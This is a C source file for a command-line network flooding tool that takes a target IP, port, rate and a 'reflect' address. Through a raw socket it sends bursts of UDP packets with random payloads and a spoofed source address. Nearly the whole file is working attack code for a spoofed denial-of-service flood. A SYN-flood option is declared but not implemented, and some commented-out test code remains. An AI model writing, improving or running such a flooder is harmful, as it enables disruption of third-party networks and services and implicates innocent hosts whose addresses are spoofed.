#include <errno.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <string.h>
#include <sys/socket.h>
#include <netdb.h>
#include <sys/socket.h>
#include <getopt.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <time.h>



struct p_ip {
    int family;  
    union {
        struct in_addr  v4;
        struct in6_addr v6;
    };
};

enum method {
    SYN_FLOOD,
    UDP_FLOOD
};

struct options {
    struct p_ip target;
    enum method method;
    unsigned int port;
    unsigned long rate;
    struct p_ip reflect;
} typedef options;



static options opts = {0};



struct ip build_ip_header(uint data_size) {
// 0b10001100
    //TODO: make a fake src in_addr struct
    struct ip ip_header;
    ip_header.ip_v = 4; // latest version
    ip_header.ip_hl = 5; // min size for normal header
    ip_header.ip_tos = 0xB8; // low delay, high throughput, priority
    ip_header.ip_len = htons(sizeof(struct ip) + sizeof(struct udphdr) + data_size); // ip + udp header length
    ip_header.ip_id = 0; // let kernel fill in
    ip_header.ip_off = 0;
    ip_header.ip_ttl = 64;
    ip_header.ip_p = IPPROTO_UDP;
    ip_header.ip_sum = 0; // let kernel fill in
    ip_header.ip_src = opts.reflect.v4; // random address
    ip_header.ip_dst = opts.target.v4;
    

    return ip_header;
};


struct udphdr build_udp_header(uint data_size) {

    struct udphdr udp_header;

    udp_header.check = 0; // dont care about checksum
    udp_header.dest = htons(6767);
    udp_header.source = htons(opts.port);
    udp_header.len = htons(8 + data_size); // minimum size

    return udp_header;

}


uint rand_between(uint min, uint max) {
    return min + rand() % (max - min + 1);
}

void fill_random_bytes(uint8_t *buf, size_t len) {
    for (size_t i = 0; i < len; i++) {
        buf[i] = rand() & 0xFF;
    }
}

void display_options() {
    char target[INET6_ADDRSTRLEN], reflect[INET6_ADDRSTRLEN];
    if (inet_ntop(opts.target.family, opts.target.family == AF_INET ? (void *)&opts.target.v4 : (void *)&opts.target.v6, target, INET6_ADDRSTRLEN) == NULL) {
	perror("Error Printing Options, inet_ntop");
	return;
    }
    if (opts.reflect.family != 0) {
        if (inet_ntop(opts.reflect.family, opts.reflect.family == AF_INET ? (void *)&opts.reflect.v4 : (void *)&opts.reflect.v6, reflect, INET6_ADDRSTRLEN) == NULL) {
	perror("Error Printing Options, inet_ntop");
	return;
    }

    }

    printf("Target: %s\n", target);
    printf("Method: %s\n", opts.method == SYN_FLOOD ? "syn_flood" : "udp_flood");
    printf("Port: %i\n", opts.port);
    printf("Rate: %lu\n", opts.rate);
    printf("Reflect IP: %s\n", opts.reflect.family == 0 ? "Not Enabled" : reflect);


}

void parse_arguments(int argc, char **argv) {
    int c;

    while (1) {
	int option_index = 0;
	static struct option long_options[] = {
	    {"target", required_argument, NULL, 't'},
	    {"method", required_argument, NULL, 'm'},
	    {"port", required_argument, NULL, 'p'},
	    {"rate", required_argument, NULL, 'r'},
	    {"reflect", required_argument, NULL, 'R'},
	    {NULL, 0, NULL, 0}
	};
	c = getopt_long(argc, argv, ":t:m:p:r:R:", long_options, &option_index);
	if (c == -1) {
	    if (opts.target.family == 0 || opts.port == 0 || opts.reflect.family == 0) {
		printf("Please supply a target and port");
		exit(EXIT_FAILURE);
	    }
	    break;
	}

	switch (c) {
	    case 't': {
		if (inet_pton(AF_INET, optarg, &opts.target.v4) == 1) {
		    opts.target.family = AF_INET;
		} else if (inet_pton(AF_INET6, optarg, &opts.target.v6) == 1) {
		    opts.target.family = AF_INET6;
		} else {
		    printf("Invalid target IP\n");
		    exit(EXIT_FAILURE);
		}
		break;
	    }
	    case 'm': {
		if (strncmp(optarg, "syn_flood", 9) == 0) {
		    opts.method = SYN_FLOOD;
		} else if (strncmp(optarg, "udp_flood", 9) == 0) {
		    opts.method = UDP_FLOOD;
		} else {
		    printf("Invalid method\n");
		    exit(EXIT_FAILURE);
		}
		break;
	    }
	    case 'p': {
		errno = 0;
		char *end;
		long port = strtol(optarg, &end, 10);
		if (*end != '\0' || end == optarg || errno == ERANGE || port < 1 || port > 65535) {
		    printf("Invalid Port Number");
		    exit(EXIT_FAILURE);
		};
		opts.port = (unsigned int)port;
		break;
	    }
	    case 'r': {
		errno = 0;
		char *end;
		long rate = strtol(optarg, &end, 10);
		if (*end != '\0' || end == optarg || errno == ERANGE || rate < 1) {
		    printf("Invalid Rate");
		    exit(EXIT_FAILURE);
		}
		opts.rate = (unsigned long)rate;
		break;
	    }
	    case 'R': {
		if (inet_pton(AF_INET, optarg, &opts.reflect.v4) == 1) {
		    opts.reflect.family = AF_INET;
		} else if (inet_pton(AF_INET6, optarg, &opts.reflect.v6) == 1) {
		    opts.reflect.family = AF_INET6;
		} else {
		    printf("Invalid reflect IP\n");
		    exit(EXIT_FAILURE);
		}
		break;
	    }
	    case '?': {
		printf("Unknown Option: %c\n", optopt);
		break;
	    }
	    case ':': {
		printf("Missing option for argument %c\n", optopt);
		break;
	    }
	    case 0: {
		// flag set
		break;
	    }
	    case 1: {
		printf("regular arg: %s\n", optarg);
		break;
	    }
	    default: {
		printf("?? getopt returned character code %c ??\n", c);
	    }
	};


    }

}

// args: -t --target [ip (string)] -m --method [string] -p --port [u32] -r --rate [u64] -R --reflect [ip (string)] 

int main(int argc, char **argv) {
    srand(time(NULL));
    int raw_sock;

    parse_arguments(argc, argv);
    
    display_options();




    if ((raw_sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW)) < 0) {
	perror("socket");
	exit(EXIT_FAILURE);
    };

    struct sockaddr_in dst_sock = {
	.sin_family = AF_INET,
	.sin_port = opts.port,
	.sin_addr = opts.target.v4
    };





    struct timespec start, end;

    clock_gettime(CLOCK_MONOTONIC, &start);
    for (int idx = 0; idx < opts.rate; idx++) { 
	int rand_data_size = rand_between(5, 50);
	struct ip ip_header = build_ip_header(rand_data_size);
	struct udphdr udp_header = build_udp_header(rand_data_size);



	uint8_t packet[sizeof(struct udphdr) + sizeof(struct ip) + rand_data_size];
	memcpy(packet, &ip_header, sizeof(struct ip));
	memcpy(packet +sizeof(struct ip), &udp_header, sizeof(udp_header));
	fill_random_bytes(packet + sizeof(struct ip) + sizeof(struct udphdr), rand_data_size);
	int n = sendto(raw_sock, packet, ntohs(ip_header.ip_len), 0, (struct sockaddr *)&dst_sock, sizeof(dst_sock));
    }

    clock_gettime(CLOCK_MONOTONIC, &end);

    double elapsed =
    (end.tv_sec  - start.tv_sec) +
    (end.tv_nsec - start.tv_nsec) / 1e9;

    printf("Elapsed time: %.6f seconds\n", elapsed);


    /*int status, sockfd;
    struct addrinfo hints;
    struct addrinfo *info, *p;

    memset(&hints, 0, sizeof hints);
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;

    status = getaddrinfo("127.0.0.1", "80", &hints, &info);

    if (status != 0) {
	printf("getaddrinfo: %s\n", gai_strerror(status));
	exit(EXIT_FAILURE);
    }

    for (p = info; p != NULL; p = p->ai_next) {
	int sockfd = socket(p->ai_family, p->ai_socktype, p->ai_protocol);
	if (sockfd == -1) {
	    perror("socket");
	    continue;
	}

	if (connect(sockfd, p->ai_addr, p->ai_addrlen) == 0) {
	    printf("good socket");
	} else {
	    perror("socket connect");
	    exit(EXIT_FAILURE);
	}
	

    }

    freeaddrinfo(info); */

}
